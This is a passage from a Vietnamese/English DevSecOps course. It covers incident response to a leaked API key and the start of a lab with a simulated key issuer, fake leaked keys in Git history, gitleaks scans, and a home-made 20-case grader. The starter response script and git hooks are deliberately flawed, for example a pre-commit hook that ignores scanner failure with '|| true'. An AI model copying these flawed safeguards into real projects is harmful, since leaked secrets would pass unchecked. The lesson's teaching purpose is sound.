<p><strong>(1–2 năm) "<code>JWT_SECRET</code> bị lộ thì khác gì xoay định kỳ?"</strong> Trả lời mẫu: không giữ khoá cũ trong thời gian chuyển tiếp, vì token giả ký bằng nó sẽ được nhận; buộc đăng nhập lại, thu hồi refresh token, rà hành động quyền cao. <em>Đào sâu:</em> vì sao không nhìn token mà phân biệt thật giả? (Cùng khoá thì chữ ký hợp lệ như nhau.) <em>Hay sai:</em> "đợi token hết hạn là được".</p>
<p><strong>(3+ năm) "Thiết kế quy trình xử lý lộ bí mật cho 20 repo."</strong> Trả lời mẫu: sổ bí mật có chủ và người dự phòng, playbook theo loại, quét và cổng chặn, nhật ký tập trung có thời gian lưu đủ, hạn thu hồi theo mức độ, diễn tập, nhìn lại không đổ lỗi. <em>Đào sâu:</em> tự động thu hồi ngay khi máy quét báo thì sao? (Báo nhầm có thể làm sập production; tự động cho loại rủi ro thấp hoặc đã xác thực, còn lại cần người duyệt nhanh.) <em>Hay sai:</em> chỉ kể công cụ, không nói ai quyết.</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Trong <code>01-thu-tu.mjs</code> thêm kịch bản C: cấp khoá mới → thu hồi khoá cũ → mới đưa khoá mới vào app. Viết ra bảng bạn <em>đoán</em> trước, rồi chạy.</li>
<li>Trong <code>05-nhat-ky.mjs</code>, sửa giá trị <code>--known</code> thành <code>203.0.113.10,198.51.100.77</code> rồi chạy. Giải thích vì sao một danh sách "địa chỉ quen" sai làm kết luận đảo ngược. Sửa lại như cũ.</li>
<li>Điền <code>owner</code> và <code>usage_log</code> cho <code>SMTP_PASSWORD</code>, chạy <code>node dso25/kich-ban.mjs check</code>.</li>
<li>Lập sổ cho dự án của bạn (ít nhất 3 bí mật, <strong>không ghi giá trị</strong>) và in kế hoạch cho một cái bằng <code>node dso25/kich-ban.mjs TÊN 20:00</code>.</li>
</ol><p><strong>Đạt khi:</strong> ở bước 1, sau "thu hồi khoá cũ" cả app lẫn kẻ lạ là <code>401</code> rồi bước cuối app trở lại <code>200</code>; ở bước 2, phần đầu đổi kết luận thành "không thấy nguồn lạ"; ở bước 3, lệnh báo <code>0 bí mật chưa có kịch bản đủ</code>; bước 4 in được bảy mốc giờ cho bí mật của bạn.</p></div>
<p>Phần này sẽ được ghép thành mốc dự án ở <a href="/courses/devsecops/learn?lessonSlug=dso-2-6-lab">lab chương 2</a>.</p>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid"><div class="kv"><span class="k">Revoke (thu hồi)</span><span class="v">Làm khoá hết hiệu lực ở nơi cấp.</span></div><div class="kv"><span class="k">Rotate (xoay khoá)</span><span class="v">Thay khoá mới và bỏ khoá cũ.</span></div><div class="kv"><span class="k">Exposure window (cửa sổ lộ)</span><span class="v">Từ lúc lộ tới lúc thu hồi.</span></div><div class="kv"><span class="k">Access / audit log (nhật ký truy cập, kiểm toán)</span><span class="v">Ghi ai làm gì, lúc nào.</span></div><div class="kv"><span class="k">Fingerprint (dấu vân tay)</span><span class="v">Một phần mã băm, để nhận ra khoá mà không lộ nó.</span></div><div class="kv"><span class="k">Playbook (kịch bản xử lý)</span><span class="v">Các bước viết sẵn cho một loại sự cố.</span></div><div class="kv"><span class="k">Blameless (không đổ lỗi)</span><span class="v">Nhìn lại để sửa hệ thống, không để phạt người.</span></div></div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Báo ngay, rồi làm khoá cũ hết mở được cửa; dọn lịch sử đứng sau.</li>
<li>Thu hồi trước hay chồng khoá là đánh đổi giữa gián đoạn và thời gian kẻ lạ còn quyền.</li>
<li>Đổi mật khẩu chưa cắt phiên đang mở; khoá ký đã lộ thì không giữ giai đoạn chuyển tiếp.</li>
<li>Đọc nhật ký từ lúc lộ, và không có bằng chứng chưa phải là bằng chứng an toàn.</li>
<li>Viết lại lịch sử không thu lại được bản sao ở clone, fork, log và bộ đệm.</li>
<li>Mỗi sự cố để lại một cách chặn có ca thử, quét lại lịch sử, và một dòng đầy đủ trong sổ bí mật.</li>
</ul>
<a class="link-card" href="https://docs.github.com/en/authentication/keeping-your-account-and-data-secure/removing-sensitive-data-from-a-repository" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Removing sensitive data</span><span class="lc-sub">Thu hồi trước; commit cũ còn ở đâu sau force push; khi nào mới nhờ GitHub Support.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡</span>
  <span class="lc-body"><span class="lc-title">OWASP — Secrets Management Cheat Sheet</span><span class="lc-sub">Vòng đời bí mật: thu hồi, xoay, ghi nhật ký và ứng cứu khi lộ.</span></span>
</a>
<a class="link-card" href="https://www.postgresql.org/docs/current/functions-admin.html" target="_blank" rel="noopener">
  <span class="lc-ico">🐘</span>
  <span class="lc-body"><span class="lc-title">PostgreSQL — System Administration Functions</span><span class="lc-sub">pg_terminate_backend làm gì và ai được gọi.</span></span>
</a>
<a class="link-card" href="https://docs.docker.com/reference/cli/docker/compose/restart/" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">Docker Docs — docker compose restart</span><span class="lc-sub">Vì sao restart không áp biến môi trường mới.</span></span>
</a>
<a class="link-card" href="https://www.microsoft.com/en-us/security/blog/2023/07/14/analysis-of-storm-0558-techniques-for-unauthorized-email-access/" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">Microsoft — Analysis of Storm-0558</span><span class="lc-sub">Một khoá ký bị lấy được dùng để tự làm token như thế nào.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🧰</span>
  <span class="lc-body"><span class="lc-title">gitleaks</span><span class="lc-sub">Cú pháp quy tắc, extend, entropy và allowlist.</span></span>
</a>
</div>
`,
    },
    {
      title: "2.6 — 🧪 Lab 2: a key leaked — respond, then shut the door + 🛠 Project milestone 2|||2.6 — 🧪 Lab 2: khoá đã lộ — ứng cứu rồi chặn cửa + 🛠 Mốc dự án 2",
      slug: "dso-2-6-lab",
      type: "EXERCISE",
      isFreePreview: true,
      description: "Lab chương 2: viết script thu hồi và xoay khoá chạy lại được, quy tắc gitleaks, hook pre-commit và pre-receive, cho máy chấm thử 20 tình huống, rồi áp vào dự án của bạn.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 2 · Lesson 2.6 · 🧪 Lab 2 + 🛠 Project milestone 2</span>
<h2>A leaked key is closed only when the old key is dead and the door is shut</h2>
<p class="lead">You receive an alert: LabFlow’s sensor ingest key is in the Git history. You write the response script, a scanning rule and two blocking hooks, then a grader tries them in twenty situations. At the end you apply the same set to your own project.</p>
<p>Give it one long evening or two short ones. You need Node.js 22 or newer, Git 2.32 or newer, gitleaks and ShellCheck, installed as in <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">lab setup 0.1</a>. Use macOS, Linux or WSL (Linux running inside Windows), because the lab relies on Unix file permissions and on a fake tool written in shell. No npm package is needed. The result boxes are output from the authoring machine (macOS arm64, Node 26.8.1, Git 2.51.1, gitleaks 8.30.1, shellcheck 0.11.0). Fingerprints, commit ids and times will differ on yours. Messages printed by the programs are in Vietnamese; the text around them explains them.</p>
<h3>The situation: “but I deleted it”</h3>
<p>This story is invented. On Friday afternoon a teammate in your SWP391 group writes: “The other day I pasted the sensor key into <code>scripts/ping.sh</code>. I removed it in the next commit, so it should be fine.” That key (<code>DEVICE_INGEST_KEY</code>) lets its holder send readings into the system in the name of a real device. Your mentor says: “Do not trust the words <em>I deleted it</em>. Make that key useless, tell me where it still is, whether a stranger has used it, and how it cannot slip in next time.”</p>
<p>Think of losing your room key. Deleting the photo of the key you accidentally posted in a group chat does not stop the key opening the door. First you <strong>change the lock</strong>. Only then do you ask who took a screenshot, check whether anything was touched, and stop photographing keys.</p>
<div class="callout ok"><p>↪ Already covered in <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3 — removing a secret from history</a>, <a href="/courses/deploy-vps/learn?lessonSlug=deploy-4-5-xoay-bi-mat">Deploy VPS 4.5 — rotating a secret</a> and <a href="/courses/git/learn?lessonSlug=git-12-1-hooks">Git 12.1 — hooks</a>: a secret that reached history has leaked; rotating means issuing a new key and dropping the old one; a hook is a script Git runs at a given moment. This lab does not reteach them. It chains them together and grades the chain.</p></div>
<p>What Chapter 2 gave you, and where you use it tonight:</p>
<table><thead><tr><th>Lesson</th><th>Main idea</th><th>Used in the lab</th></tr></thead><tbody>
<tr><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-1-neu-da-hoc">2.1</a></td><td>One secret leaves copies in many places; scanners have blind spots</td><td>Copy inventory; the limits section</td></tr>
<tr><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-2-pre-commit">2.2</a></td><td>Custom rules; hooks can be skipped; a broken scanner must block</td><td><code>gitleaks.toml</code>, <code>pre-commit</code></td></tr>
<tr><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-3-quet-lich-su">2.3</a></td><td>Other branches and commit messages are often missed</td><td>Inventory over all refs (names that point at commits)</td></tr>
<tr><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-4-push-protection">2.4</a></td><td>A block on the receiving side cannot be switched off by the pusher</td><td><code>pre-receive</code></td></tr>
<tr><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">2.5</a></td><td>Revoke first; read the logs; write a record that holds no key</td><td><code>ung-cuu.mjs</code></td></tr>
</tbody></table>
<h3>Map of the scene: where the key sits</h3>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">An old commit of <code>scripts/ping.sh</code></div><div class="lz-nsub">The current file is clean, the history is not.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">A commit message</div><div class="lz-nsub">It is in no file at all.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">The <code>spike/iot</code> branch</div><div class="lz-nsub">Deleted locally, still on the server.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">A CI log file</div><div class="lz-nsub">Entirely outside Git. CI (continuous integration) is the machine that runs checks on every push.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">The live <code>.env</code></div><div class="lz-nsub">The only legitimate copy; after rotation it must hold the new key.</div></div></div>
</div>
<p>Tonight’s work goes in this order. The first four steps are <strong>incident response</strong> (handling what has already happened), the last two are prevention.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Revoke</span><span class="lz-d">The issuer rejects the old key.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Issue anew</span><span class="lz-d">Write it to <code>.env</code>, test 200 and 401.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Investigate</span><span class="lz-d">Usage log and remaining copies.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Record</span><span class="lz-d">The fingerprint, not the key.</span></div>
<div class="lz-step"><span class="lz-k">Step 5</span><span class="lz-t">Teach the scanner</span><span class="lz-d">One rule for exactly this key shape.</span></div>
<div class="lz-step"><span class="lz-k">Step 6</span><span class="lz-t">Build the doors</span><span class="lz-d">On your machine and on the server.</span></div>
</div>
<p>A <strong>fingerprint</strong> in this lab is the first 12 characters of the key’s SHA-256. SHA-256 is a one-way hash: the same input gives the same output, and the output cannot be computed backwards. So you can say “which key” in chat or in a report without pasting the key. This works because the key is a long random string; the hash of a password chosen by a person can be guessed against, so do not publish that.</p>
<h3>The task and requirements</h3>
<ol>
<li><strong>Revoke first.</strong> The first operation that changes anything at the issuer must revoke exactly the leaked key. The price: real devices and applications still using this key get 401 until the new key is loaded into them, so after issuing you must update <em>the devices too</em>, not just the server’s <code>.env</code>. The lab still revokes first (rather than overlapping two keys, see <a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">lesson 2.5</a>) because this key lets a stranger write fake data.</li>
<li><strong>Issue a new key</strong> into <code>labflow/.env</code>, keeping the other lines, with file mode 600 (only the owner reads and writes). Test: the old key gets 401 (the HTTP code for “not authenticated”), the new one gets 200.</li>
<li><strong>Spread no further copies:</strong> print no key to the screen and write no key into <code>evidence/</code>.</li>
<li><strong>Take inventory</strong> of every place that <em>still</em> holds the old key after rotation, on every ref and outside Git too.</li>
<li><strong>Read the log</strong> and name the unfamiliar address that used the key successfully.</li>
<li><strong>Survive failure:</strong> if revocation fails, exit non-zero having changed nothing; after a failure halfway, running again finishes the job; running again issues no extra key. “Running many times gives the same result” is called <strong>idempotent</strong>.</li>
<li><strong>Do not rewrite history</strong> in the response script. That needs the whole team to be told first.</li>
<li><strong>Block the next one</strong> with <code>gitleaks.toml</code>, <code>pre-commit</code> and <code>pre-receive</code>. <code>pre-receive</code> is a hook that runs on the Git server before it accepts pushed commits. A broken scanner must block, even when it breaks and still exits 0.</li>
</ol>
<p>The grader knows your work only through this contract, so keep the names. The exit code is the number a program returns when it ends: 0 means fine, anything else means a problem.</p>
<pre><code class="language-text">&lt;your-folder&gt;/ung-cuu.mjs     node ung-cuu.mjs &lt;lab-folder&gt;
&lt;your-folder&gt;/gitleaks.toml   copied next to both hooks
&lt;your-folder&gt;/pre-commit      runs in labflow/.git/hooks/
&lt;your-folder&gt;/pre-receive     runs in server.git/hooks/

&lt;lab-folder&gt;/evidence/su-co.json
{ "secret": "...", "fingerprint": "...", "revokedAt": "...",
  "places": ["history:&lt;path&gt;", "message:&lt;first 7 characters of the commit&gt;", "disk:&lt;path inside the lab folder&gt;"],
  "unknownSources": ["&lt;IP address&gt;"], "notDone": ["..."] }</code></pre>
<h3>Starter code 1: the key issuer and the scene</h3>
<p>Create the folders and type (or copy) the files with exactly these names. Leave <code>loi-giai/</code> (solution) empty until the end. You work in <code>cua-toi/</code> (mine).</p>
<pre><code class="language-bash">mkdir -p dso26/khoi-dau dso26/cua-toi dso26/loi-giai
cd dso26</code></pre>
<p><code>nha-cung-cap.mjs</code> plays the key issuer. It is a <strong>simulation</strong>: one JSON file instead of a real service. It keeps the three behaviours you need (issue, revoke, log each call) and ignores everything else, such as the network, permissions or propagation delay.</p>
<pre><code class="language-javascript">// SIMULATION of LabFlow's "device key issuer" using a JSON file. Stores fingerprints, never keys.
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';

export const fingerprint = (key) =&gt; crypto.createHash('sha256').update(key).digest('hex').slice(0, 12);
export const newKey = () =&gt; 'lfd_' + crypto.randomBytes(16).toString('hex');

export function provider(lab) {
  const file = path.join(lab, 'provider', 'state.json');
  const read = () =&gt; JSON.parse(fs.readFileSync(file, 'utf8'));
  const write = (s) =&gt; fs.writeFileSync(file, JSON.stringify(s, null, 1));
  // LAB_FAIL=revoke or issue: pretend the issuer is broken for exactly that operation
  const maybeFail = (op) =&gt; { if (process.env.LAB_FAIL === op) throw new Error(&#96;provider: &#36;{op} failed (503)&#96;); };
  const event = (s, type, fp) =&gt; s.events.push({ type, fp, at: new Date().toISOString() });
  return {
    status: (fp) =&gt; read().keys[fp] ?? 'unknown',
    call(key, ip) {                       // one API call made with a key: it is written to the log
      const s = read();
      const fp = fingerprint(key);
      const code = s.keys[fp] === 'active' ? 200 : 401;
      s.log.push({ at: new Date().toISOString(), ip, fp, code });
      write(s);
      return code;
    },
    revoke(fp) { maybeFail('revoke'); const s = read(); s.keys[fp] = 'revoked'; event(s, 'revoke', fp); write(s); },
    issue() {
      maybeFail('issue');
      const s = read(); const key = newKey();
      s.keys[fingerprint(key)] = 'active'; event(s, 'issue', fingerprint(key)); write(s);
      return key;
    },
    log: () =&gt; read().log,
    events: () =&gt; read().events,
  };
}</code></pre>
<p><code>01-dung-lab.mjs</code> builds a working repo <code>labflow</code>, a bare Git “server” <code>server.git</code> (bare repository: Git data only, no checked-out files), a CI log and the issuer’s log. The key is generated randomly each time, so no source file contains a string that looks like a real key.</p>
<pre><code class="language-javascript">// Builds the FAKE scene of a key leak. Usage: node 01-dung-lab.mjs [lab-folder]
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { fingerprint, newKey } from './nha-cung-cap.mjs';

// Ignore your own git configuration, so every machine behaves the same
export const env = {
  ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1',
  GIT_AUTHOR_NAME: 'lab', GIT_AUTHOR_EMAIL: 'lab@example.invalid',
  GIT_COMMITTER_NAME: 'lab', GIT_COMMITTER_EMAIL: 'lab@example.invalid',
};
export const sh = (cwd, cmd, args, extra = {}) =&gt; spawnSync(cmd, args, { cwd, env: { ...env, ...extra }, encoding: 'utf8' });
export const git = (cwd, ...args) =&gt; {
  const r = sh(cwd, 'git', args);
  if (r.status !== 0) throw new Error(&#96;git &#36;{args[0]}: &#36;{r.stderr}&#96;);
  return r.stdout.trim();
};
export const write = (file, text) =&gt; { fs.mkdirSync(path.dirname(file), { recursive: true }); fs.writeFileSync(file, text); };

export function buildLab(dir) {
  const lab = path.resolve(dir);
  // Delete only a folder this script created itself (it has the marker file)
  if (fs.existsSync(lab) &amp;&amp; !fs.existsSync(path.join(lab, '.dso26'))) throw new Error(&#96;&#36;{lab} không phải thư mục lab, không xoá&#96;);
  fs.rmSync(lab, { recursive: true, force: true });
  write(path.join(lab, '.dso26'), '');
  const repo = path.join(lab, 'labflow');
  const server = path.join(lab, 'server.git');
  fs.mkdirSync(repo);
  git(lab, 'init', '-q', '--bare', '-b', 'main', server);
  git(repo, 'init', '-q', '-b', 'main');
  git(repo, 'remote', 'add', 'origin', server);
  const put = (f, text) =&gt; write(path.join(repo, f), text);
  const commit = (msg) =&gt; { git(repo, 'add', '-A'); git(repo, 'commit', '-qm', msg); return git(repo, 'rev-parse', 'HEAD'); };

  const key = newKey();                  // a FAKE key, new every run
  put('.gitignore', '.env*&#92;n');           // also .env.tmp, which the response script could leave behind
  put('src/ingest.js', 'export const key = process.env.DEVICE_INGEST_KEY;&#92;n');
  commit('labflow: nhan du lieu cam bien');
  put('scripts/ping.sh', &#96;#!/usr/bin/env bash&#92;nexec node scripts/simulate.js &#36;{key}&#92;n&#96;);
  const leaked = commit('script gia lap cam bien');
  put('scripts/ping.sh', '#!/usr/bin/env bash&#92;nexec node scripts/simulate.js "$DEVICE_INGEST_KEY"&#92;n');
  commit('doc khoa tu bien moi truong');
  put('docs/sensor.md', 'Cam bien phong A: doc nhiet do moi phut.&#92;n');
  commit(&#96;ghi chu: thu bang &#36;{key}&#96;);
  git(repo, 'switch', '-q', '-c', 'spike/iot');
  put('docs/note.md', &#96;Thiet bi mau dung &#36;{key}&#92;n&#96;);
  commit('thu thiet bi mau');
  git(repo, 'push', '-q', 'origin', 'main', 'spike/iot');
  git(repo, 'switch', '-q', 'main');
  git(repo, 'branch', '-q', '-D', 'spike/iot');   // the branch now exists only on the server

  fs.writeFileSync(path.join(repo, '.env'), &#96;PORT=4000&#92;nDEVICE_INGEST_KEY=&#36;{key}&#92;nLOG_LEVEL=info&#92;n&#96;, { mode: 0o600 });
  write(path.join(lab, 'ci-logs', 'run-42.txt'), &#96;+ node scripts/simulate.js &#36;{key}&#92;nsent 3 readings&#92;n&#96;);
  const fp = fingerprint(key);
  const row = (at, ip) =&gt; ({ at, ip, fp, code: 200 });
  write(path.join(lab, 'provider', 'state.json'), JSON.stringify({
    keys: { [fp]: 'active' }, events: [],
    log: [row('2026-12-01T02:10:00Z', '203.0.113.10'), row('2026-12-03T18:41:00Z', '198.51.100.77'),
      row('2026-12-04T02:10:00Z', '203.0.113.10')],
  }, null, 1));
  // The "alert" you receive: it points to the place and copies no value
  write(path.join(lab, 'canh-bao.json'), JSON.stringify({
    secret: 'DEVICE_INGEST_KEY', commit: leaked, path: 'scripts/ping.sh', knownSources: ['203.0.113.10'],
  }, null, 1));
  return { lab, repo, server, key, fp, leaked };
}

if (process.argv[1] &amp;&amp; fs.realpathSync(process.argv[1]) === import.meta.filename) {
  const { lab, repo } = buildLab(process.argv[2] ?? 'tmp/dso26-lab');
  console.log(&#96;đã dựng &#36;{path.relative(process.cwd(), lab)}&#96;);
  console.log(&#96;commit trên mọi nhánh: &#36;{git(repo, 'rev-list', '--all', '--count')}&#96;);
  console.log(&#96;nhánh ở máy: &#36;{git(repo, 'branch', '--format=%(refname:short)')}&#96;);
  console.log(&#96;nhánh nhớ từ máy chủ: &#36;{git(repo, 'branch', '-r', '--format=%(refname:short)').split('&#92;n').join(', ')}&#96;);
}</code></pre>
<pre><code class="language-bash">node 01-dung-lab.mjs</code></pre>
<div class="out">đã dựng tmp/dso26-lab
commit trên mọi nhánh: 5
nhánh ở máy: main
nhánh nhớ từ máy chủ: origin/main, origin/spike/iot</div>
<div class="callout warn"><p><strong>Safety.</strong> Everything is fake and lives under <code>tmp/</code>. The script deletes only a folder carrying the marker file <code>.dso26</code> that it created itself. Never put a real key into the lab, not even “to make it realistic”.</p></div>
<h3>Baseline: what the default scanner sees</h3>
<p>A <strong>baseline</strong> is the measurement taken before fixing anything. <code>02-do-nen.mjs</code> runs real gitleaks two ways: over history (<code>git</code>) and over files on disk (<code>dir</code>).</p>
<pre><code class="language-javascript">// Baseline: scan the scene with REAL gitleaks and default rules, fixing nothing yet.
import path from 'node:path';
import { sh } from './01-dung-lab.mjs';

const lab = path.resolve(process.argv[2] ?? 'tmp/dso26-lab');
const scan = (label, args) =&gt; {
  const r = sh(lab, 'gitleaks', [...args, '--redact', '--no-banner', '--log-level', 'error',
    '--exit-code', '7', '--report-format', 'json', '--report-path', '-']);
  if (![0, 7].includes(r.status)) throw new Error(&#96;gitleaks exit &#36;{r.status}: &#36;{r.stderr}&#96;);
  const found = JSON.parse(r.stdout).map((f) =&gt; &#96;&#36;{f.File}:&#36;{f.StartLine} &#36;{f.RuleID}&#96;);
  console.log(&#96;&#36;{label.padEnd(30)}: &#36;{found.length} phát hiện &#36;{found.join(', ')}&#96;);
};
scan('gitleaks git (mọi commit)', ['git', 'labflow']);
scan('gitleaks dir (tệp trên đĩa)', ['dir', '.']);</code></pre>
<pre><code class="language-bash">node 02-do-nen.mjs</code></pre>
<div class="out">gitleaks git (mọi commit)     : 0 phát hiện
gitleaks dir (tệp trên đĩa)   : 1 phát hiện labflow/.env:2 generic-api-key</div>
<p>The key is in history, in a commit message, on another branch and in a CI log. Yet the history scan reports <strong>0</strong> findings. The disk scan sees only <code>.env</code>, because there the key follows a variable name containing <code>KEY</code>, so the general rule <code>generic-api-key</code> matches. Elsewhere it is a bare string, and gitleaks has not been taught LabFlow’s own <code>lfd_…</code> shape.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — reading “0 findings” as “clean”.</strong> Zero only says that no rule matched inside the scope scanned. Before trusting a scanner, plant a test bait with the exact shape of your key and see whether it rings, like pressing the test button on a smoke detector.</p></div>
<h3>Starter code 2: the “delete it and done” reflex</h3>
<p>The four files in <code>khoi-dau/</code> (starter) look reasonable and are wrong. Read them, guess where each one leaks, then run.</p>
<p><code>khoi-dau/ung-cuu.mjs</code>:</p>
<pre><code class="language-javascript">// STARTER response: the most common reflex. Usage: node ung-cuu.mjs &lt;lab-folder&gt;
import fs from 'node:fs';
import path from 'node:path';
import { execFileSync } from 'node:child_process';

const lab = path.resolve(process.argv[2]);
const repo = path.join(lab, 'labflow');
const alert = JSON.parse(fs.readFileSync(path.join(lab, 'canh-bao.json'), 'utf8'));

fs.rmSync(path.join(repo, alert.path), { force: true });   // "delete the leaked spot"
execFileSync('git', ['-C', repo, 'add', '-A']);
execFileSync('git', ['-C', repo, 'commit', '-qm', 'remove key']);
console.log('Đã xử lý xong sự cố.');</code></pre>
<p><code>khoi-dau/gitleaks.toml</code>:</p>
<pre><code class="language-text">[extend]
useDefault = true</code></pre>
<p><code>khoi-dau/pre-commit</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# STARTER hook on the developer machine
gitleaks git --pre-commit --staged --no-banner --log-level error || true</code></pre>
<p><code>khoi-dau/pre-receive</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# STARTER hook on the Git server
gitleaks git . --no-banner --log-level error</code></pre>
<pre><code class="language-bash">node 01-dung-lab.mjs
node khoi-dau/ung-cuu.mjs tmp/dso26-lab
cp khoi-dau/* cua-toi/
# run the next line once you have saved 03-cham.mjs (section "The grader")
node 03-cham.mjs cua-toi</code></pre>
<div class="out">Đã xử lý xong sự cố.</div>
<p>The script says the incident is handled. In fact it just deleted a file that was <em>already clean</em> (the current version reads the key from an environment variable), the old key still calls the API, it is still in history, and there is now a commit named <code>remove key</code> that tells an outsider where to look.</p>
<p><strong>Your working loop:</strong> edit the files in <code>cua-toi/</code>, run <code>node 03-cham.mjs cua-toi</code>, read the <code>FAIL</code> lines, then fix and rerun until 20/20. Right after copying from <code>khoi-dau/</code> the score is 2/20.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Edit</span><span class="lz-t"><code>cua-toi/</code></span><span class="lz-d">One safeguard at a time.</span></div><div class="lz-step"><span class="lz-k">Grade</span><span class="lz-t"><code>node 03-cham.mjs cua-toi</code></span><span class="lz-d">See which cases are still red.</span></div><div class="lz-step"><span class="lz-k">Repeat</span><span class="lz-t">Until 20/20</span><span class="lz-d">Only then open the solution.</span></div></div>
<h3>The grader: twenty situations</h3>
<p>Each situation rebuilds the scene from scratch, so one case cannot dirty another. Part A (K01–K11) grades the response script. Part B (K12–K20) installs the other three files as hooks and then really commits and pushes. This grader was written for this lesson; it is not an existing tool.</p>
<table><thead><tr><th>Case</th><th>The question it asks</th></tr></thead><tbody>
<tr><td>K01, K02, K05</td><td>Is the old key dead, is the new one alive, was revocation first?</td></tr>
<tr><td>K03, K04</td><td>Did you leak more while responding?</td></tr>
<tr><td>K06, K07</td><td>Where are copies left, and which stranger used it?</td></tr>
<tr><td>K08–K11</td><td>Rerun, broken issuer, and was history rewritten?</td></tr>
<tr><td>K12–K15, K19</td><td>Can a new key of the same shape slip through any door?</td></tr>
<tr><td>K16–K18, K20</td><td>Any false block, lost default rules, or doors wide open when the scanner breaks?</td></tr>
</tbody></table>
<pre><code class="language-javascript">// HOME-MADE grader: each situation rebuilds the scene, then runs your work.
// Usage: node 03-cham.mjs &lt;folder with ung-cuu.mjs, gitleaks.toml, pre-commit, pre-receive&gt;
import fs from 'node:fs';
import path from 'node:path';
import { buildLab, sh, git, write } from './01-dung-lab.mjs';
import { provider, fingerprint, newKey } from './nha-cung-cap.mjs';

const sol = path.resolve(process.argv[2] ?? 'khoi-dau');
const root = path.resolve('tmp', &#96;dso26-cham-&#36;{path.basename(sol)}&#96;);
const KEY = /lfd_[0-9a-f]{32}/g;
const read = (f) =&gt; (fs.existsSync(f) ? fs.readFileSync(f, 'utf8') : '');
const envKey = (lab) =&gt; read(path.join(lab, 'labflow', '.env')).match(/^DEVICE_INGEST_KEY=(.*)$/m)?.[1] ?? '';
const respond = (lab, extra) =&gt; sh(path.dirname(sol), 'node', [path.join(sol, 'ung-cuu.mjs'), lab], { ...extra });
const report = (lab) =&gt; { try { return JSON.parse(read(path.join(lab, 'evidence', 'su-co.json'))); } catch { return {}; } };
const sameSet = (a, b) =&gt; Array.isArray(a) &amp;&amp; JSON.stringify([...a].sort()) === JSON.stringify([...b].sort());
const refs = (repo) =&gt; git(repo, 'for-each-ref', '--format=%(objectname)').split('&#92;n');
const filesIn = (d) =&gt; (fs.existsSync(d) ? fs.readdirSync(d, { recursive: true }).map((f) =&gt; path.join(d, f)).filter((f) =&gt; fs.statSync(f).isFile()) : []);

let passed = 0; let total = 0;
function check(id, name, fn) {
  total++;
  let ok = false;
  try { ok = fn(buildLab(path.join(root, id))) === true; } catch { ok = false; }
  if (ok) passed++;
  console.log(&#96;&#36;{ok ? 'PASS' : 'FAIL'} &#36;{id} &#36;{name}&#96;);
}

// ---- Part A: response ----
check('K01', 'khoá đã lộ bị từ chối', (s) =&gt; { respond(s.lab); return provider(s.lab).call(s.key, '192.0.2.1') === 401; });
check('K02', 'khoá mới chạy được, .env giữ dòng khác, quyền 600', (s) =&gt; {
  respond(s.lab);
  const text = read(path.join(s.repo, '.env'));
  return envKey(s.lab) !== s.key &amp;&amp; provider(s.lab).call(envKey(s.lab), '192.0.2.1') === 200 &amp;&amp;
    text.includes('PORT=4000&#92;n') &amp;&amp; text.includes('LOG_LEVEL=info&#92;n') &amp;&amp;
    (fs.statSync(path.join(s.repo, '.env')).mode &amp; 0o777) === 0o600;
});
check('K03', 'màn hình không in khoá nào', (s) =&gt; {
  const r = respond(s.lab);
  return r.status === 0 &amp;&amp; envKey(s.lab) !== s.key &amp;&amp; !(r.stdout + r.stderr).match(KEY);
});
check('K04', 'bằng chứng không chứa khoá nào', (s) =&gt; {
  respond(s.lab);
  const files = filesIn(path.join(s.lab, 'evidence'));
  return files.length &gt; 0 &amp;&amp; files.every((f) =&gt; !read(f).match(KEY));
});
check('K05', 'thu hồi là thao tác đầu tiên', (s) =&gt; {
  respond(s.lab);
  const first = provider(s.lab).events()[0];
  return first?.type === 'revoke' &amp;&amp; first.fp === s.fp;
});
check('K06', 'kiểm kê đúng bốn chỗ còn bản sao', (s) =&gt; {
  const msg = git(s.repo, 'log', '--all', '--format=%h', '--abbrev=7', '--grep=thu bang');
  respond(s.lab);
  return sameSet(report(s.lab).places, ['history:scripts/ping.sh', 'history:docs/note.md', &#96;message:&#36;{msg}&#96;,
    'disk:ci-logs/run-42.txt']);
});
